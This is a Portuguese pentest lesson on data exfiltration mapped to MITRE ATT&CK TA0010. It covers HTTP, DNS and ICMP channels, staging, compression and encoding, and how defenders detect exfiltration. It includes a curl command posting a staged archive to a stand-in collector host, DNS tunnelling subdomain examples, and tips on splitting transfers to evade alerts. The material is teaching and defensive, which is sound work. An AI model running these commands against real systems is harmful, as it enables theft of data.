## Introdução

Em um teste de invasão, chegar aos dados é o objetivo que prova o impacto real de uma falha, e tirar esses dados do ambiente de forma controlada é a fase chamada exfiltração. Demonstrar que uma base de clientes ou um conjunto de credenciais poderia sair da rede é o que transforma uma vulnerabilidade técnica em um risco de negócio que a diretoria entende. O MITRE ATT&CK organiza essas técnicas sob a tática Exfiltration, de identificador TA0010, que descreve os canais e métodos usados para mover dados para fora de um ambiente comprometido. Esta aula é voltada a testes autorizados, você só exfiltra dados de sistemas que tem permissão por escrito para testar, e mesmo assim com cuidado redobrado sobre quais dados toca, pratique as técnicas de canal em laboratório próprio com dados fictícios.

Nesta aula você vai conhecer os principais canais de exfiltração, entender o papel do staging e da compressão e do encoding, reconhecer ferramentas e padrões, saber como a defesa detecta esse tráfego, e situar tudo na tática Exfiltration do ATT&CK com técnicas reais.

Objetivos de aprendizado:

- Reconhecer os canais de exfiltração mais comuns, HTTP/HTTPS, DNS e ICMP
- Entender staging, compressão e encoding antes de exfiltrar
- Identificar padrões que a defesa usa para detectar exfiltração
- Situar as técnicas na tática Exfiltration TA0010 do MITRE ATT&CK
- Compreender os trade-offs entre volume, velocidade e discrição de cada canal

## Canais de exfiltração

O canal é o caminho pelo qual os dados saem, e a escolha equilibra três coisas, o volume que você precisa mover, a velocidade e a discrição. No ATT&CK, exfiltrar pelo mesmo canal já usado para comando e controle é a técnica Exfiltration Over C2 Channel, T1041, e usar um protocolo ou canal diferente é Exfiltration Over Alternative Protocol, T1048.

O **HTTP e HTTPS** são o canal mais usado, porque se misturam ao tráfego web legítimo que toda rede permite. Com HTTPS o conteúdo ainda vai cifrado, dificultando a inspeção. Suporta volume alto e boa velocidade, e um upload para um servidor externo parece uma navegação comum. A fragilidade é que proxies corporativos e filtros podem registrar destinos incomuns ou volumes de saída fora do padrão.

O **DNS tunneling** esconde dados dentro de consultas DNS. Como quase toda rede permite resolução de nomes, mesmo quando bloqueia o resto, o DNS vira um túnel discreto, os dados são codificados em subdomínios de uma consulta para um domínio que o atacante controla, por exemplo `ZGFkb3M.exfil.exemplo.com`, e o servidor autoritativo do atacante lê o que veio no nome. É lento e tem banda baixíssima por causa dos limites de tamanho do DNS, mas é extremamente furtivo e costuma atravessar onde tudo mais é bloqueado. No ATT&CK isso cai em Exfiltration Over Alternative Protocol, T1048.

O **ICMP tunneling** embute dados no campo de payload dos pacotes de ping. Como o ICMP echo request carrega dados arbitrários, você pode preencher esse campo com pedaços do arquivo. É de banda baixa e muitas redes bloqueiam ICMP de saída, mas quando o ping está liberado funciona como canal alternativo discreto.

| Canal | Volume | Velocidade | Discrição | Técnica ATT&CK |
| --- | --- | --- | --- | --- |
| HTTP/HTTPS | Alto | Alta | Média | T1041, T1048 |
| DNS tunneling | Muito baixo | Muito baixa | Alta | T1048 |
| ICMP tunneling | Baixo | Baixa | Média | T1048 |

A regra prática é simples, para muito dado rápido use HTTPS, para passar por uma rede restritiva onde só o DNS sai use o túnel DNS e aceite a lentidão.

## Staging, compressão e encoding

Antes de enviar, quase sempre vale preparar os dados, e essa preparação é o staging. No ATT&CK, reunir os dados em um ponto antes de exfiltrar é a técnica Data Staged, T1074, e comprimir ou cifrar os dados coletados é Archive Collected Data, T1560.

O **staging** é juntar num único lugar o que está espalhado. Em vez de exfiltrar dezenas de arquivos de diretórios diferentes, você copia tudo para uma pasta temporária, o que organiza o envio e reduz o número de operações observáveis.

A **compressão** reduz o volume, o que importa muito em canais lentos como DNS, menos bytes significam menos consultas e menos tempo exposto. Um `tar` com `gzip` é o mais comum:

```bash
tar -czf /tmp/stage.tar.gz /caminho/dos/dados
```

O **encoding** adapta os dados ao canal. O DNS, por exemplo, só aceita certos caracteres em nomes, então os dados binários precisam virar algo compatível, e base64 ou base32 resolvem isso. Converter um arquivo para base64 em uma linha:

```bash
base64 -w0 /tmp/stage.tar.gz > /tmp/stage.b64
```

O `-w0` desliga a quebra de linha, deixando tudo em uma sequência contínua mais fácil de fatiar em pedaços do tamanho que o canal aceita. A ordem natural é reunir, comprimir e então codificar, reunir primeiro organiza, comprimir depois diminui, e codificar por último adapta o resultado final ao canal escolhido.

## Padrões, ferramentas e exemplos

Em laboratório, um envio HTTP de um arquivo preparado pode ser tão simples quanto um `curl` para um servidor que você controla:

```bash
curl -X POST --data-binary @/tmp/stage.b64 https://coletor.exemplo.com/up
```

Do lado receptor, um servidor web simples aceita a requisição e grava o conteúdo. Para o canal DNS, a ideia conceitual é fatiar o arquivo codificado em pedaços e emitir uma consulta por pedaço, onde cada pedaço vira um rótulo de subdomínio:

```text
parte1.dados.exfil.exemplo.com
parte2.dados.exfil.exemplo.com
parte3.dados.exfil.exemplo.com
```

O servidor DNS autoritativo do atacante, rodando sob o domínio `exfil.exemplo.com`, registra cada consulta, remonta as partes na ordem e decodifica o resultado de volta ao arquivo original. Ferramentas conhecidas de pesquisa automatizam esse processo de fatiar, consultar e remontar, e o importante é entender o mecanismo, cada bit de dado viaja escondido no nome que está sendo resolvido, nunca no corpo de uma conexão direta.

A leitura que você deve levar é que todo canal de exfiltração é um protocolo legítimo sendo usado para carregar dados que ele não deveria carregar, e é exatamente essa torção do uso normal que a defesa procura.

## Como a defesa detecta

Entender a detecção ajuda a demonstrar o risco com precisão no relatório. A defesa procura anomalias no tráfego de saída:

- **Volume anormal**, uma máquina que de repente envia muito mais dados do que recebe, ou muito acima da sua linha de base, levanta suspeita
- **Destinos incomuns**, conexões ou consultas para domínios e IPs que ninguém mais na rede acessa
- **Padrões de DNS suspeitos**, consultas com subdomínios longos, de alta entropia, em volume alto para um mesmo domínio, são a assinatura clássica de tunelamento
- **Horários estranhos**, grandes transferências fora do horário de trabalho
- **ICMP com payload grande**, pings não costumam carregar muitos bytes de dado, um payload cheio chama atenção

Soluções de DLP, de Data Loss Prevention, inspecionam o conteúdo que sai procurando dados sensíveis como números de cartão ou documentos, e ferramentas de análise de tráfego medem a linha de base de cada host para flagrar desvios. É por isso que a compressão e a fragmentação em envios pequenos e espaçados são usadas, elas tentam ficar abaixo dos limiares que disparam o alerta.

## A tática Exfiltration TA0010

A tática Exfiltration, TA0010, agrupa as técnicas cujo objetivo é roubar dados do ambiente. Vale conhecer os identificadores reais para mapear seu trabalho no relatório:

| Técnica | ID | Ideia |
| --- | --- | --- |
| Exfiltration Over C2 Channel | T1041 | Sair pelo mesmo canal do comando e controle |
| Exfiltration Over Alternative Protocol | T1048 | Usar protocolo diferente, como DNS ou ICMP |
| Automated Exfiltration | T1020 | Exfiltrar de forma automatizada por scripts |
| Exfiltration Over Web Service | T1567 | Usar serviço web legítimo como destino |
| Scheduled Transfer | T1029 | Enviar em horários agendados para se misturar |
| Transfer Data to Cloud Account | T1537 | Mover dados para conta de nuvem controlada |

As táticas vizinhas também importam, Data Staged T1074 e Archive Collected Data T1560 ficam sob Collection, TA0009, a fase anterior, porque preparar os dados vem antes de enviá-los. Documentar a exfiltração pelos IDs do ATT&CK no relatório diz ao defensor exatamente qual detecção deveria ter disparado e onde o monitoramento tem uma lacuna.

## Dicas e erros comuns

- Escolha o canal pelo trade-off certo, HTTPS para volume e velocidade, DNS para discrição onde o resto é bloqueado
- Comprima antes de codificar, a ordem reunir, comprimir, codificar minimiza o volume que atravessa o canal
- Erro comum, exfiltrar grandes volumes de uma vez, isso estoura a linha de base e dispara alerta na hora, fracione e espace
- Erro comum, esquecer que HTTPS cifra o transporte mas não esconde o destino nem o volume, um proxy ainda vê para onde e quanto saiu
- Em um pentest real, combine antes com o cliente quais dados podem ser tocados, prefira dados fictícios ou amostras mínimas para provar o canal sem expor informação sensível de verdade
- Registre cada técnica pelo ID do ATT&CK, isso converte sua exfiltração de prova em recomendação defensiva acionável

## Resumo

Você viu que o canal de exfiltração equilibra volume, velocidade e discrição, com HTTPS carregando muito e rápido, o DNS tunneling sendo lento mas furtivo, e o ICMP servindo de alternativa onde o ping está liberado. Entendeu o preparo com staging, compressão e encoding na ordem reunir, comprimir e codificar, conheceu os padrões que a defesa usa para detectar, volume anormal, destinos incomuns e consultas DNS de alta entropia, e situou tudo na tática Exfiltration TA0010 do MITRE ATT&CK com técnicas reais como T1041, T1048 e T1567.

### Mini-tarefa

Em laboratório próprio e com dados fictícios, faça o seguinte:

1. Crie uma pasta de staging e copie para ela alguns arquivos de teste que você mesmo gere
2. Comprima a pasta com `tar -czf` e depois codifique o arquivo resultante em base64 com `-w0`
3. Compare o tamanho antes e depois da compressão e anote quantos bytes você economizou
4. Abra o site do MITRE ATT&CK, navegue até Exfiltration TA0010, escolha a técnica T1048 e liste suas subtécnicas

## Referências

- [MITRE ATT&CK - Exfiltration (TA0010)](https://attack.mitre.org/tactics/TA0010/)
- [MITRE ATT&CK - Exfiltration Over Alternative Protocol (T1048)](https://attack.mitre.org/techniques/T1048/)
- [MITRE ATT&CK - Exfiltration Over C2 Channel (T1041)](https://attack.mitre.org/techniques/T1041/)
- [MITRE ATT&CK - Archive Collected Data (T1560)](https://attack.mitre.org/techniques/T1560/)
